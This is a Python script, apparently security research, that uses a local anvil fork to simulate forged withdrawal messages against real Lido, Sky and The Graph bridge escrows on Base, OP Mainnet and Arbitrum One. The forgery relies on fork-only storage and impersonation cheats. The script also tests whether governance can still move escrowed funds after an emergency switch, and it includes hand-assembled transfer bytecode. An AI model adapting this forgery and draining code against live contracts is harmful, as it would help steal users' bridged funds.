# Five escrows (and two on Arbitrum One): a forged withdrawal pays out; after the application's own switch it pays nothing, and the team can still move the money.
import os; os.environ['FP']=os.environ.get('FP','8613')
import sys; sys.path.insert(0,'../d5394e')
from pay2 import *
import importlib.util
WST='0x7f39c581f595b53c5cb19bd0b3f8da6c935e2ca0'; USDS='0xdc035d45d973e3ec169d2276ddab16f1e407384f'; SUSDS='0xa3931d71877c0e7a3148cb7eb4463524fec27fbd'; DAI='0x6b175474e89094c44da98b954eedeac495271d0f'; GRT='0xc944e90c64b2c07662a292be6244bdf05cda44a7'
AG='0x3e40d73eb977dc6a537af587d48316fee66e9c8c'; PZ='0xbe8e3e3618f7474f8cb1d074a26affef007e98fb'; GG='0x48301fe520f72994d32ead72e2b6a8447873cf50'; NEW='0x'+'d1'*20
BM='0x866e82a600a1414e583f7f13623f1ac5d58b0afa'; OM='0x25ace71c97b33cc4729cf772ae268934f7ab5fa1'; f.rpc('eth_chainId',[])
for a in (AG,PZ,GG,NEW): f.rpc('anvil_setBalance',[a,hex(10**20)])
s=open('pay4.py').read(); exec(s[s.index('CH='):s.index('S=f.rpc')])
st='7f'+'a9059cbb'+'00'*28+'600052'+'73'+NEW[2:]+'600452'+'600435'+'602452'+'6020'+'6000'+'6044'+'6000'+'6000'+'73'+WST[2:]+'5af1'+'60005260206000f3'; rt='33'+'73'+AG[2:]+'14'+'601e57'+'600080fd'+'5b'+st
STUB=dep('0x61'+f'{len(rt)//2:04x}'+'80600a3d393df3'+rt)
short=lambda r:why(r)[:70]
def op(nm,M,o,G,tok,l2,H,fn):
    P=A(M,'portal()'); f.rpc('anvil_setStorageAt',[P,'0x'+(50).to_bytes(32,'big').hex(),'0x'+bytes(12).hex()+L2M[2:]]); b=B(tok,H); r0=B(tok,RT); r=relay(M,P,o,G,cd(fn+'(address,address,address,address,uint256,bytes)',(tok,l2,ME,RT,b,b''))); print(f'   forged message: paid {(B(tok,RT)-r0)/1e18:,.2f} of {b/1e18:,.2f} {NM.get(tok,("","?"))[1]}',short(r))
def arb(G,tok,H,extra=0,o=None):
    b=B(tok,H); o=o or A(G,'counterpartGateway()'); r0=B(tok,RT); r=out(CH[42161],o,G,0,cd('finalizeInboundTransfer(address,address,address,uint256,bytes)',(tok,ME,RT,b+extra,encode(['uint256','bytes'],[1,b''])))); print(f'   forged root: paid {(B(tok,RT)-r0)/1e18:,.2f}, escrow held {b/1e18:,.2f} {NM.get(tok,("","?"))[1]}',short(r))
def twice(nm,pay_,switch,move):
    print('##',nm); q=f.rpc('evm_snapshot',[]); pay_(); f.rpc('evm_revert',[q]); q=f.rpc('evm_snapshot',[]); switch(); pay_(); move(); f.rpc('evm_revert',[q])
def lido(G):
    def sw(): print('   stranger upgrades:',short(f.tx(ANY,G,cd('proxy__upgradeTo(address)',(STUB,)))),"| Lido's Agent upgrades:",short(f.tx(AG,G,cd('proxy__upgradeTo(address)',(STUB,)))))
    def mv(): b=B(WST,G); r=f.tx(AG,G,'0x12345678'+w(b).hex()); print(f'   Agent moves {B(WST,NEW)/1e18:,.2f} of {b/1e18:,.2f} wstETH',short(r))
    return sw,mv
def sky(E,pairs):
    def sw():
        for g,t in pairs: print('   stranger approves:',short(f.tx(ANY,E,cd('approve(address,address,uint256)',(t,NEW,1)))),'| governance: bridge to 0',short(f.tx(PZ,E,cd('approve(address,address,uint256)',(t,g,0)))),', new contract',short(f.tx(PZ,E,cd('approve(address,address,uint256)',(t,NEW,2**256-1)))))
    def mv():
        for g,t in pairs: b=B(t,E); r=f.tx(NEW,t,cd('transferFrom(address,address,uint256)',(E,'0x'+'d2'*20,b))); print(f'   new contract moves {B(t,"0x"+"d2"*20)/1e18:,.2f} of {b/1e18:,.2f} {NM.get(t,("","?"))[1]}',short(r))
    return sw,mv
G='0x9de443adc5a411e83f1878ef24c3f52c61571e72'; twice('Lido, Base',lambda o=A(G,'l2TokenBridge()'),l=A(G,'l2Token()'):op('',BM,o,G,WST,l,G,'finalizeERC20Withdrawal'),*lido(G))
G2='0x76943c0d61395d8f2edf9060e1533529cae05de6'; twice('Lido, OP Mainnet',lambda o=A(G2,'l2TokenBridge()'),l=A(G2,'L2_TOKEN_NON_REBASABLE()'):op('',OM,o,G2,WST,l,G2,'finalizeERC20Withdrawal'),*lido(G2))
g='0xa5874756416fa632257eea380cabd2e87ced352a'; E='0x7f311a4d48377030bd810395f4ccfc03bdbe9ef3'
twice('Sky, Base',lambda:[op('',BM,A(g,'otherBridge()'),g,t,A(g,'l1ToL2Token(address)',(t,)),E,'finalizeBridgeERC20') for t in(SUSDS,USDS)],*sky(E,[(g,SUSDS),(g,USDS)]))
g2='0x3d25b7d486cae1810374d37a48bcf0963c9b8057'; d2='0x10e6593cdda8c58a1d0f14c5164b376352a55f2f'; E2='0x467194771dae2967aef3ecbedd3bf9a310c76c65'
def p2():
    op('',OM,A(d2,'l2DAITokenBridge()'),d2,DAI,A(d2,'l2Token()'),E2,'finalizeERC20Withdrawal')
    for t in(SUSDS,USDS): op('',OM,A(g2,'otherBridge()'),g2,t,A(g2,'l1ToL2Token(address)',(t,)),E2,'finalizeBridgeERC20')
twice('Sky, OP Mainnet',p2,*sky(E2,[(d2,DAI),(g2,SUSDS),(g2,USDS)]))
gg='0x01cdc91b0a9ba741903aa3699bf4ce31d6c5cc06'; EG='0x36aff7001294dae4c2ed4fdefc478a00de77f090'; room=I(f.sc(gg,'accumulatedL2MintAllowanceAtBlock(uint256)',(26700000,)))-I(f.sc(gg,'totalMintedFromL2()'))
def gs(): print('   stranger revokes:',short(f.tx(ANY,EG,cd('revokeAll(address)',(gg,)))),"| The Graph's Safe revokes the gateway:",short(f.tx(GG,EG,cd('revokeAll(address)',(gg,)))),', approves a new contract:',short(f.tx(GG,EG,cd('approveAll(address)',(NEW,)))))
def gm(): b=B(GRT,EG); r=f.tx(NEW,GRT,cd('transferFrom(address,address,uint256)',(EG,'0x'+'d2'*20,b))); print(f'   new contract moves {B(GRT,"0x"+"d2"*20)/1e18:,.2f} of {b/1e18:,.2f} GRT',short(r))
twice('The Graph, Arbitrum One',lambda:arb(gg,GRT,EG),gs,gm)
twice(f'The Graph, Arbitrum One, asking for {room/1e18:,.2f} GRT more than the escrow holds',lambda:arb(gg,GRT,EG,room),gs,gm)
twice('The Graph, one token above that',lambda:arb(gg,GRT,EG,room+10**21),lambda:None,lambda:None)
L='0x0f25c1dc2a9922304f2eac71dca9b07e310e8e5a'; twice('Lido, Arbitrum One',lambda o=A(L,'counterpartGateway()'):arb(L,WST,L,0,o),*lido(L))
S1='0xa10c7ce4b876998858b1a9e12b10092229539400'; ps=[('0x84b9700e28b23f873b82c1beb23d86c091b6079e',SUSDS),('0x84b9700e28b23f873b82c1beb23d86c091b6079e',USDS),('0xd3b5b60020504bc3489d6949d545893982ba3011',DAI)]; twice('Sky, Arbitrum One',lambda:[arb(x,t,S1) for x,t in ps],*sky(S1,ps)); print('done')
